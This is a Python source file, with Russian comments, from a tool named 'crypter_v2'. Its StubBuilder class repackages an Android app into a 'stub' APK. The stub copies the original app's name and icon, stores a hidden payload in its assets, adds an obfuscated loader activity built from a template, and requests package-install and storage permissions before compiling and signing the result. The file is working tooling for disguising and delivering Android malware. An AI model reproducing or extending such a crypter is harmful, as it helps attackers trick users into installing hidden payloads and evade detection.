"""Сборщик stub APK с обфускацией."""
import logging
import os
import shutil
import subprocess
import zipfile
from pathlib import Path
from xml.sax.saxutils import escape

from crypter_v2.templates.loader_template import LoaderTemplate

logger = logging.getLogger(__name__)


class StubBuilder:
    """Строит stub APK с обфусцированным лоадером."""
    
    def __init__(self):
        self.android_home = None
        self.build_tools = None
        self.platform = None
        self.aapt_path = None
        self.d8_path = None
        self.apksigner_path = None
        self.zipalign_path = None
        self.javac_path = None
        self.keytool_path = None
        self.keystore = None
        self.keystore_pass = os.getenv("ANDROID_KEYSTORE_PASS", "android")
        self.key_alias = os.getenv("ANDROID_KEY_ALIAS")
        self.temp_dir = Path("temp/stub_build_v2")
        self.temp_dir.mkdir(parents=True, exist_ok=True)
        logger.info("StubBuilder initialized")
    
    def build_stub_apk(self, apk_path: str, hidden_payload: bytes, 
                       string_obfuscator, payload_hider) -> str:
        """
        Строит stub APK с обфускацией.
        
        Args:
            apk_path: Путь к оригинальному APK
            hidden_payload: Скрытый payload
            string_obfuscator: Обфускатор строк
            payload_hider: Скрыватель payload
        """
        logger.info(f"Building stub APK, payload size: {len(hidden_payload)} bytes")
        
        self._ensure_toolchain()
        apk_info = self.extract_apk_info(apk_path)
        
        project_dir = self.temp_dir / "stub_project"
        if project_dir.exists():
            shutil.rmtree(project_dir)
        
        logger.info(f"Creating stub project: {project_dir}")
        
        # Создаем структуру проекта
        (project_dir / "src" / "com" / "loader").mkdir(parents=True)
        (project_dir / "res" / "values").mkdir(parents=True)
        (project_dir / "res" / "mipmap").mkdir(parents=True)
        (project_dir / "res" / "xml").mkdir(parents=True)
        (project_dir / "assets").mkdir(parents=True)
        
        # Извлекаем ресурсы из оригинального APK
        self.extract_resources(apk_path, project_dir, apk_info)
        
        # Сохраняем payload
        payload_file = project_dir / "assets" / "payload.bin"
        with open(payload_file, "wb") as f:
            f.write(hidden_payload)
        logger.info(f"Payload saved: {payload_file}")
        
        # Генерируем обфусцированный лоадер
        loader_code = LoaderTemplate.generate(
            string_obfuscator,
            payload_hider,
            apk_info
        )
        
        with open(
            project_dir / "src" / "com" / "loader" / "LoaderActivity.java",
            "w",
            encoding="utf-8"
        ) as f:
            f.write(loader_code)
        
        # Генерируем манифест
        manifest = self.generate_manifest(apk_info)
        with open(project_dir / "AndroidManifest.xml", "w", encoding="utf-8") as f:
            f.write(manifest)
        
        # Создаем ресурсы
        self._create_resources(project_dir, apk_info)
        
        # Компилируем и собираем
        logger.info("Compiling Java sources")
        self.compile_java(project_dir)
        
        logger.info("Converting to DEX")
        self.convert_to_dex(project_dir)
        
        logger.info("Packaging APK")
        unsigned_apk = self.package_apk(project_dir)
        
        logger.info("Signing APK")
        signed_apk = self.sign_apk(unsigned_apk)
        
        logger.info(f"Stub APK built: {signed_apk}")
        return signed_apk

    def _create_resources(self, project_dir: Path, apk_info: dict):
        """Создает XML ресурсы."""
        strings_xml = f"""<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">{self._xml_text(apk_info["label"])}</string>
</resources>"""
        with open(project_dir / "res" / "values" / "strings.xml", "w", encoding="utf-8") as f:
            f.write(strings_xml)
        
        file_paths_xml = """<?xml version="1.0" encoding="utf-8"?>
<paths xmlns:android="http://schemas.android.com/apk/res/android">
    <cache-path name="cache" path="." />
    <files-path name="files" path="." />
    <external-files-path name="external_files" path="." />
</paths>"""
        with open(project_dir / "res" / "xml" / "file_paths.xml", "w", encoding="utf-8") as f:
            f.write(file_paths_xml)
    
    @staticmethod
    def _xml_text(value: str) -> str:
        """Экранирование для XML."""
        return escape(str(value or ""))
    
    @staticmethod
    def _xml_attr(value: str) -> str:
        """Экранирование атрибутов XML."""
        return escape(str(value or ""), {'"': "&quot;"})
    
    def generate_manifest(self, apk_info: dict) -> str:
        """Генерирует AndroidManifest.xml."""
        package = "com.loader"
        label = self._xml_attr(apk_info.get("label", "App"))
        min_sdk = apk_info.get("min_sdk", "21")
        target_sdk = apk_info.get("target_sdk", "34")
        
        return f'''<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="{package}"
    android:versionCode="1"
    android:versionName="1.0">

    <uses-sdk
        android:minSdkVersion="{min_sdk}"
        android:targetSdkVersion="{target_sdk}" />

    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES" />
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE" />

    <application
        android:label="{label}"
        android:icon="@mipmap/ic_launcher"
        android:roundIcon="@mipmap/ic_launcher_round"
        android:allowBackup="false"
        android:requestLegacyExternalStorage="true">

        <activity
            android:name=".LoaderActivity"
            android:exported="true"
            android:theme="@android:style/Theme.DeviceDefault.Light.NoActionBar">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
            <intent-filter>
                <action android:name="INSTALL_COMMIT" />
            </intent-filter>
        </activity>

        <provider
            android:name="androidx.core.content.FileProvider"
            android:authorities="{package}.fileprovider"
            android:exported="false"
            android:grantUriPermissions="true">
            <meta-data
                android:name="android.support.FILE_PROVIDER_PATHS"
                android:resource="@xml/file_paths" />
        </provider>

    </application>

</manifest>'''
    
    # Методы из оригинального stub_builder для работы с Android SDK
    @staticmethod
    def _pick_highest_version(paths: list) -> Path:
        """Выбирает самую новую версию из списка путей."""
        if not paths:
            return None
        
        def sort_key(path: Path):
            parts = []
            for item in path.name.replace("-", ".").split("."):
                parts.append(int(item) if item.isdigit() else item)
            return parts
        
        return sorted(paths, key=sort_key, reverse=True)[0]
    
    @staticmethod
    def _first_existing_path(candidates: list) -> Path:
        """Возвращает первый существующий путь."""
        for candidate in candidates:
            if candidate and candidate.exists():
                return candidate
        return None
    
    @staticmethod
    def _which(candidates: list) -> str:
        """Ищет исполняемый файл в PATH."""
        for candidate in candidates:
            resolved = shutil.which(candidate)
            if resolved:
                return resolved
        return None
    
    def _find_android_home(self) -> Path:
        """Находит Android SDK."""
        env_candidates = [
            os.getenv("ANDROID_HOME"),
            os.getenv("ANDROID_SDK_ROOT"),
        ]
        for value in env_candidates:
            if value:
                candidate = Path(value).expanduser()
                if candidate.exists():
                    return candidate
        
        home = Path.home()
        local_app_data = os.getenv("LOCALAPPDATA")
        path_candidates = [
            Path(local_app_data) / "Android" / "Sdk" if local_app_data else None,
            home / "AppData" / "Local" / "Android" / "Sdk",
            home / "Android" / "Sdk",
            home / "Android" / "sdk",
            home / "Library" / "Android" / "sdk",
            Path("/opt/android-sdk"),
        ]
        return self._first_existing_path([p for p in path_candidates if p is not None])
    
    def _find_build_tools_dir(self, android_home: Path) -> Path:
        """Находит директорию build-tools."""
        build_tools_root = android_home / "build-tools"
        if not build_tools_root.exists():
            return None
        return self._pick_highest_version([p for p in build_tools_root.iterdir() if p.is_dir()])
    
    def _find_platform_dir(self, android_home: Path) -> Path:
        """Находит директорию platform."""
        platforms_root = android_home / "platforms"
        if not platforms_root.exists():
            return None
        return self._pick_highest_version([p for p in platforms_root.iterdir() if p.is_dir()])
    
    def _resolve_tool_from_dir(self, base_dir: Path, names: list) -> str:
        """Ищет инструмент в директории."""
        if base_dir:
            for name in names:
                candidate = base_dir / name
                if candidate.exists():
                    return str(candidate)
        return self._which(names)
    
    def _resolve_java_tool(self, tool_name: str) -> str:
        """Ищет Java инструмент."""
        java_home = os.getenv("JAVA_HOME")
        candidates = []
        if java_home:
            java_bin = Path(java_home) / "bin"
            candidates.extend([
                str(java_bin / f"{tool_name}.exe"),
                str(java_bin / f"{tool_name}.bat"),
                str(java_bin / tool_name),
            ])
        
        for candidate in candidates:
            if Path(candidate).exists():
                return candidate
        
        return self._which([f"{tool_name}.exe", f"{tool_name}.bat", tool_name])
    
    def _resolve_keystore(self) -> tuple:
        """Находит keystore."""
        env_keystore = os.getenv("ANDROID_KEYSTORE")
        if env_keystore:
            return Path(env_keystore).expanduser(), False
        
        debug_keystore = Path.home() / ".android" / "debug.keystore"
        return debug_keystore, True
    
    def _ensure_debug_keystore(self, keystore_path: Path):
        """Создает debug keystore если не существует."""
        if keystore_path.exists():
            return
        
        keystore_path.parent.mkdir(parents=True, exist_ok=True)
        if not self.keytool_path:
            raise RuntimeError("Keystore not found and keytool unavailable")
        
        cmd = [
            self.keytool_path,
            "-genkeypair", "-v",
            "-keystore", str(keystore_path),
            "-storepass", "android",
            "-alias", "androiddebugkey",
            "-keypass", "android",
            "-keyalg", "RSA",
            "-keysize", "2048",
            "-validity", "10000",
            "-dname", "CN=Android Debug,O=Android,C=US",
        ]
        subprocess.run(cmd, check=True, capture_output=True, text=True)
    
    def _ensure_toolchain(self):
        """Проверяет наличие всех необходимых инструментов."""
        if all([
            self.android_home, self.build_tools, self.platform,
            self.aapt_path, self.d8_path, self.apksigner_path,
            self.zipalign_path, self.javac_path, self.keystore
        ]):
            return
        
        android_home = self._find_android_home()
        if not android_home:
            raise RuntimeError("Android SDK not found. Set ANDROID_HOME")
        
        build_tools_dir = self._find_build_tools_dir(android_home)
        if not build_tools_dir:
            raise RuntimeError(f"build-tools not found in {android_home}")
        
        platform_dir = self._find_platform_dir(android_home)
        if not platform_dir or not (platform_dir / "android.jar").exists():
            raise RuntimeError(f"Platform with android.jar not found in {android_home}")
        
        self.android_home = str(android_home)
        self.build_tools = str(build_tools_dir)
        self.platform = str(platform_dir)
        self.aapt_path = self._resolve_tool_from_dir(build_tools_dir, ["aapt.exe", "aapt"])
        self.d8_path = self._resolve_tool_from_dir(build_tools_dir, ["d8.bat", "d8.cmd", "d8"])
        self.apksigner_path = self._resolve_tool_from_dir(
            build_tools_dir, ["apksigner.bat", "apksigner.cmd", "apksigner"]
        )
        self.zipalign_path = self._resolve_tool_from_dir(build_tools_dir, ["zipalign.exe", "zipalign"])
        self.javac_path = self._resolve_java_tool("javac")
        self.keytool_path = self._resolve_java_tool("keytool")
        
        missing = []
        for label, value in [
            ("aapt", self.aapt_path),
            ("d8", self.d8_path),
            ("apksigner", self.apksigner_path),
            ("zipalign", self.zipalign_path),
            ("javac", self.javac_path),
        ]:
            if not value:
                missing.append(label)
        
        if missing:
            raise RuntimeError(f"Missing tools: {', '.join(missing)}")
        
        keystore_path, uses_debug_keystore = self._resolve_keystore()
        if uses_debug_keystore:
            self._ensure_debug_keystore(keystore_path)
            if not self.key_alias:
                self.key_alias = "androiddebugkey"
            if "ANDROID_KEYSTORE_PASS" not in os.environ:
                self.keystore_pass = "android"
        else:
            if not keystore_path.exists():
                raise RuntimeError(f"Keystore not found: {keystore_path}")
            if not self.key_alias:
                self.key_alias = "mykey"
        
        self.keystore = str(keystore_path)

    @staticmethod
    def _extract_named_value(line: str, key: str):
        """Извлекает значение из строки aapt."""
        marker = f"{key}='"
        start = line.find(marker)
        if start == -1:
            return None
        start += len(marker)
        end = line.find("'", start)
        if end == -1:
            return None
        return line[start:end]
    
    @staticmethod
    def _extract_first_quoted_value(line: str):
        """Извлекает первое значение в кавычках."""
        parts = line.split("'")
        if len(parts) >= 2:
            return parts[1]
        return None
    
    @staticmethod
    def _append_icon_candidate(candidates: list, icon_path: str):
        """Добавляет кандидата иконки."""
        if icon_path and icon_path not in candidates:
            candidates.append(icon_path)
    
    @staticmethod
    def _icon_priority(path: str):
        """Определяет приоритет иконки."""
        lowered = path.lower()
        density_order = [
            "xxxhdpi", "xxhdpi", "xhdpi", "anydpi",
            "hdpi", "mdpi", "drawable", "ldpi"
        ]
        extension_order = {
            ".png": 4, ".webp": 3, ".jpg": 2, ".jpeg": 2
        }
        
        density_score = 0
        for index, token in enumerate(density_order):
            if token in lowered:
                density_score = len(density_order) - index
                break
        
        extension_score = extension_order.get(Path(path).suffix.lower(), 0)
        return density_score, extension_score, len(path)
    
    def _find_best_icon_path(self, zip_ref: zipfile.ZipFile, apk_info: dict):
        """Находит лучшую иконку в APK."""
        supported_extensions = {".png", ".webp", ".jpg", ".jpeg"}
        archive_names = zip_ref.namelist()
        archive_name_set = set(archive_names)
        
        for candidate in apk_info["icon_candidates"]:
            if (candidate in archive_name_set and 
                Path(candidate).suffix.lower() in supported_extensions):
                return candidate
        
        icon_stems = {
            Path(candidate).stem
            for candidate in apk_info["icon_candidates"]
            if candidate
        }
        icon_stems.update({"ic_launcher", "app_icon"})
        
        fallback_icons = []
        for name in archive_names:
            suffix = Path(name).suffix.lower()
            if not name.startswith("res/") or suffix not in supported_extensions:
                continue
            
            stem = Path(name).stem
            if stem in icon_stems or "ic_launcher" in stem:
                fallback_icons.append(name)
        
        if not fallback_icons:
            return None
        
        fallback_icons.sort(key=self._icon_priority, reverse=True)
        return fallback_icons[0]
    
    def extract_apk_info(self, apk_path: str) -> dict:
        """Извлекает метаданные из APK."""
        logger.info(f"Extracting APK metadata: {apk_path}")
        info = {
            "package": "com.app",
            "label": Path(apk_path).stem,
            "version_code": "1",
            "version_name": "1.0",
            "min_sdk": "21",
            "target_sdk": "34",
            "icon": None,
            "icon_candidates": [],
            "original_filename": Path(apk_path).name,
        }
        
        try:
            self._ensure_toolchain()
        except RuntimeError as exc:
            logger.warning(f"Toolchain unavailable: {exc}")
            return info
        
        cmd = [self.aapt_path, "dump", "badging", apk_path]
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        if result.returncode != 0:
            logger.warning(f"aapt dump failed: {result.stderr.strip()}")
        
        for line in result.stdout.splitlines():
            if line.startswith("package:"):
                info["package"] = self._extract_named_value(line, "name") or info["package"]
                info["version_code"] = self._extract_named_value(line, "versionCode") or info["version_code"]
                info["version_name"] = self._extract_named_value(line, "versionName") or info["version_name"]
            elif line.startswith("sdkVersion:"):
                info["min_sdk"] = self._extract_first_quoted_value(line) or info["min_sdk"]
            elif line.startswith("targetSdkVersion:"):
                info["target_sdk"] = self._extract_first_quoted_value(line) or info["target_sdk"]
            elif line.startswith("application-label:"):
                info["label"] = self._extract_first_quoted_value(line) or info["label"]
            elif line.startswith("application:"):
                info["label"] = self._extract_named_value(line, "label") or info["label"]
                self._append_icon_candidate(
                    info["icon_candidates"],
                    self._extract_named_value(line, "icon")
                )
            elif line.startswith("application-icon"):
                self._append_icon_candidate(
                    info["icon_candidates"],
                    self._extract_first_quoted_value(line)
                )
        
        if info["icon_candidates"]:
            info["icon"] = info["icon_candidates"][0]
        
        logger.info(f"APK info: {info['package']}, {info['label']}, v{info['version_name']}")
        return info
    
    def extract_resources(self, apk_path: str, project_dir: Path, apk_info: dict):
        """Извлекает ресурсы из APK."""
        icon_extracted = False
        
        try:
            with zipfile.ZipFile(apk_path, "r") as zip_ref:
                icon_path = self._find_best_icon_path(zip_ref, apk_info)
                if icon_path:
                    icon_data = zip_ref.read(icon_path)
                    suffix = Path(icon_path).suffix.lower() or ".png"
                    mipmap_dir = project_dir / "res" / "mipmap"
                    mipmap_dir.mkdir(parents=True, exist_ok=True)
                    
                    with open(mipmap_dir / f"ic_launcher{suffix}", "wb") as f:
                        f.write(icon_data)
                    with open(mipmap_dir / f"ic_launcher_round{suffix}", "wb") as f:
                        f.write(icon_data)
                    
                    icon_extracted = True
                    logger.info(f"Extracted icon: {icon_path}")
        except Exception as exc:
            logger.warning(f"Failed to extract icon: {exc}")
        
        if not icon_extracted:
            mipmap_dir = project_dir / "res" / "mipmap"
            mipmap_dir.mkdir(parents=True, exist_ok=True)
            
            xml_icon = """<?xml version="1.0" encoding="utf-8"?>
<shape xmlns:android="http://schemas.android.com/apk/res/android"
    android:shape="rectangle">
    <solid android:color="#4CAF50"/>
    <corners android:radius="8dp"/>
</shape>"""
            with open(mipmap_dir / "ic_launcher.xml", "w", encoding="utf-8") as f:
                f.write(xml_icon)
            with open(mipmap_dir / "ic_launcher_round.xml", "w", encoding="utf-8") as f:
                f.write(xml_icon)
    
    def compile_java(self, project_dir: Path):
        """Компилирует Java код."""
        src_file = project_dir / "src" / "com" / "loader" / "LoaderActivity.java"
        output_dir = project_dir / "bin" / "classes"
        output_dir.mkdir(parents=True, exist_ok=True)
        
        cmd = [
            self.javac_path,
            "-source", "1.8",
            "-target", "1.8",
            "-bootclasspath", f"{self.platform}/android.jar",
            "-d", str(output_dir),
            str(src_file),
        ]
        
        subprocess.run(cmd, check=True)
    
    def convert_to_dex(self, project_dir: Path):
        """Конвертирует .class в DEX."""
        classes_dir = project_dir / "bin" / "classes"
        class_files = list(classes_dir.rglob("*.class"))
        if not class_files:
            raise RuntimeError("No .class files found")
        
        cmd = [
            self.d8_path,
            "--lib", f"{self.platform}/android.jar",
            "--output", str(project_dir / "bin"),
            *[str(f) for f in class_files],
        ]
        
        subprocess.run(cmd, check=True)
    
    def package_apk(self, project_dir: Path) -> str:
        """Упаковывает APK."""
        unsigned_apk = project_dir / "stub_unsigned.apk"
        dex_file = project_dir / "bin" / "classes.dex"
        assets_dir = project_dir / "assets"
        
        cmd = [
            self.aapt_path,
            "package",
            "-f",
            "-M", str(project_dir / "AndroidManifest.xml"),
            "-S", str(project_dir / "res"),
            "-A", str(assets_dir),
            "-I", f"{self.platform}/android.jar",
            "-F", str(unsigned_apk),
        ]
        
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode != 0:
            raise Exception(f"aapt package failed: {result.stderr}")
        
        with zipfile.ZipFile(str(unsigned_apk), "a", compression=zipfile.ZIP_DEFLATED) as apk_zip:
            apk_zip.write(str(dex_file), "classes.dex")
        
        return str(unsigned_apk)
    
    def sign_apk(self, unsigned_apk: str) -> str:
        """Подписывает APK."""
        aligned_apk = unsigned_apk.replace("_unsigned.apk", "_aligned.apk")
        signed_apk = unsigned_apk.replace("_unsigned.apk", "_signed.apk")
        
        cmd = [
            self.zipalign_path,
            "-f", "4",
            unsigned_apk,
            aligned_apk,
        ]
        
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode != 0:
            raise Exception(f"zipalign failed: {result.stderr}")
        
        cmd = [
            self.apksigner_path,
            "sign",
            "--ks", self.keystore,
            "--ks-pass", f"pass:{self.keystore_pass}",
            "--ks-key-alias", self.key_alias,
            "--key-pass", f"pass:{self.keystore_pass}",
            "--out", signed_apk,
            aligned_apk,
        ]
        
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode != 0:
            raise Exception(f"apksigner failed: {result.stderr}")
        
        cmd = [self.apksigner_path, "verify", signed_apk]
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode != 0:
            raise Exception(f"Verification failed: {result.stderr}")
        
        return signed_apk
